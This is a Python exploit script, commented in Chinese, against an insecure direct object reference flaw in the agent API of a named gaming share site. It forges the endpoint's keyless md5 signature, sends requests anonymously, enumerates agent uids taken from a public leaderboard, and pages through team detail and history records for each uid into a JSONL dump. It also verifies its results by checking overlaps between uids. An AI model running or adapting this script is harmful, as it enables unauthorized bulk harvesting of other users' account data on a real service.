#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
share.nb9game.org /api/agent/{teamDay,teamDetailDay,history} 无会话无归属校验 (IDOR)
用法:
  python nb9game_share_agent_idor.py --uid 64099670 --date 2026-11-05
  python nb9game_share_agent_idor.py --uids-file agents.txt --max-pages 20 --delay 3.2 --out dump.jsonl

前置: 无任何账号/token/Cookie；uid 为代理 uid（可从同品牌游戏网关 dt=55 的 5301 公开代理榜枚举）。
签名: body sign = md5(f"{ms},{uid},0")，无密钥、无时效；query 的 sign 不被校验，可省略。
"""
import argparse, hashlib, json, sys, time, urllib.parse, urllib.request

BASE = "https://share.nb9game.org"
UA = "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36"
# 注意: 若本机 DNS 被 TUN 劫持成 198.18.x, 需绕过系统代理；必要时用 --resolve 等价手法固定真实 A。

def sign_for(ms, uid):
    # 唯一鉴权点：无密钥 md5，第三段固定 0
    return hashlib.md5(f"{ms},{uid},0".encode()).hexdigest()

def post(path, body, timeout=20):
    ms = body.get("ms", "AUTO")
    body = dict(body)
    body["sign"] = sign_for(ms, body["uid"])
    data = urllib.parse.urlencode(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST", headers={
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        # 不发送 Cookie / Authorization / token —— 全程匿名
    })
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 不走本机代理
    with opener.open(req, timeout=timeout) as r:
        raw = r.read()
        return r.status, json.loads(raw.decode("utf-8", "replace"))

def team_day(uid, ms="AUTO"):
    return post("/api/agent/teamDay", {"uid": uid, "type": 1, "search": 0, "ms": ms})

def team_detail_day(uid, date, page=1, ms="AUTO"):
    return post("/api/agent/teamDetailDay", {
        "uid": uid, "date": date, "agent1": 0, "agent2": 0,
        "field": 3, "sort": "desc", "page": page, "search": 0, "ms": ms,
    })

def history(uid, ms="AUTO"):
    return post("/api/agent/history", {"uid": uid, "ms": ms})

def dump_uid(uid, date, max_pages, delay, out):
    res = {"uid": uid}
    st, j = team_day(uid)
    res["teamDay"] = {"status": st, "code": j.get("code"), "rows": len((j.get("data") or {}).get("list") or [])}
    print(f"[teamDay] uid={uid} status={st} code={j.get('code')} rows={res['teamDay']['rows']}", file=sys.stderr)

    rows, page = [], 1
    while page <= max_pages:
        st, j = team_detail_day(uid, date, page)
        d = j.get("data") or {}
        lst = d.get("list") or []
        rows.extend(lst)
        print(f"[teamDetailDay] uid={uid} page={page} status={st} rows={len(lst)} has_more={d.get('has_more')}", file=sys.stderr)
        if not d.get("has_more"):
            break
        page += 1
        time.sleep(delay)
    res["teamDetailDay"] = {"pages": page, "total_rows": len(rows), "rows": rows}

    try:
        st, j = history(uid)
        res["history"] = {"status": st, "code": j.get("code"), "data": j.get("data")}
        print(f"[history] uid={uid} status={st} code={j.get('code')}", file=sys.stderr)
    except Exception as e:
        res["history"] = {"error": repr(e)}

    if out:
        with open(out, "a", encoding="utf-8") as f:
            f.write(json.dumps(res, ensure_ascii=False) + "\n")
    return res

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--uid")
    ap.add_argument("--uids-file")
    ap.add_argument("--date", required=False, help="YYYY-MM-DD，默认本地当天")
    ap.add_argument("--max-pages", type=int, default=20)
    ap.add_argument("--delay", type=float, default=3.2)
    ap.add_argument("--out", default="")
    a = ap.parse_args()
    date = a.date or time.strftime("%Y-%m-%d")

    uids = []
    if a.uid:
        uids.append(a.uid.strip())
    if a.uids_file:
        with open(a.uids_file, encoding="utf-8") as f:
            uids += [x.strip() for x in f if x.strip()]
    if not uids:
        ap.error("需要 --uid 或 --uids-file")

    allres = []
    for i, uid in enumerate(uids):
        try:
            allres.append(dump_uid(uid, date, a.max_pages, a.delay, a.out))
        except Exception as e:
            print(f"[ERR] uid={uid}: {e}", file=sys.stderr)
        if i != len(uids) - 1:
            time.sleep(a.delay)

    # 判据自检：不同 uid 的下级集合是否有交集；不存在的 uid 是否为空
    sets = {}
    for r in allres:
        sub = {row.get("myself_uid") or row.get("agent1") for row in (r.get("teamDetailDay") or {}).get("rows", [])}
        sets[r["uid"]] = sub
    print(json.dumps({k: len(v) for k, v in sets.items()}, ensure_ascii=False), file=sys.stderr)
    keys = list(sets)
    for i in range(len(keys)):
        for k in range(i + 1, len(keys)):
            inter = sets[keys[i]] & sets[keys[k]]
            print(f"交集 {keys[i]} ∩ {keys[k]} = {len(inter)}", file=sys.stderr)
            if inter:
                print("[!] 有交集：可能存在静态回显/缓存，需复核", file=sys.stderr)

if __name__ == "__main__":
    main()